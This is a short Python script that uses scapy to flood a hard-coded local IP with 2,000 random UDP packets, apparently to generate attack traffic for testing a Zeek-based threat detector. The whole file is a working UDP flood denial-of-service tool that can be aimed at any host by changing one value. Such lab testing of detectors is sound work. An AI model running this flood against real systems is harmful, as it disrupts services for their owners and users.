# fake_threat.py

from scapy.all import send, IP, UDP, Raw, RandShort, RandString
from random import randint
import time

def generate_udp_flood(target_ip, num_packets):
    """
    Sends a rapid burst of UDP packets with random payloads to simulate a UDP Flood DoS attack.
    """
    print(f"🚀 Starting aggressive UDP flood simulation against {target_ip}...")
    print(f"Sending {num_packets} packets. Press Ctrl+C to stop early.")
    
    try:
        for i in range(num_packets):
            # Craft a UDP packet with a random source port and random data payload
            packet = IP(dst=target_ip) / UDP(sport=RandShort(), dport=randint(1, 65535)) / Raw(RandString(size=randint(50, 500)))
            
            # Send the packet as fast as possible
            send(packet, verbose=0, inter=0.002)
            
            if (i + 1) % 200 == 0:
                print(f"  ... Sent {i + 1}/{num_packets} packets ...")

        print(f"✅ Simulation complete. Sent {num_packets} packets.")

    except KeyboardInterrupt:
        print("\n🛑 Simulation stopped by user.")
    except Exception as e:
        print(f"An error occurred: {e}")

if __name__ == "__main__":
    # ###############################################################
    # ### Your new local IP address has been set below.           ###
    # ###############################################################
    TARGET = "172.17.56.54"  # <-- Updated with your new IP address.
    PACKET_COUNT = 2000

    print("--- AI Threat Detector Test ---")
    print(f"This script will simulate a UDP flood DoS attack.")
    print(f"Target: {TARGET}")
    print("\nMake sure your 'zeek_detector.py' script is running in another terminal.")
    input("Press Enter to start the simulation...")
    
    generate_udp_flood(TARGET, PACKET_COUNT)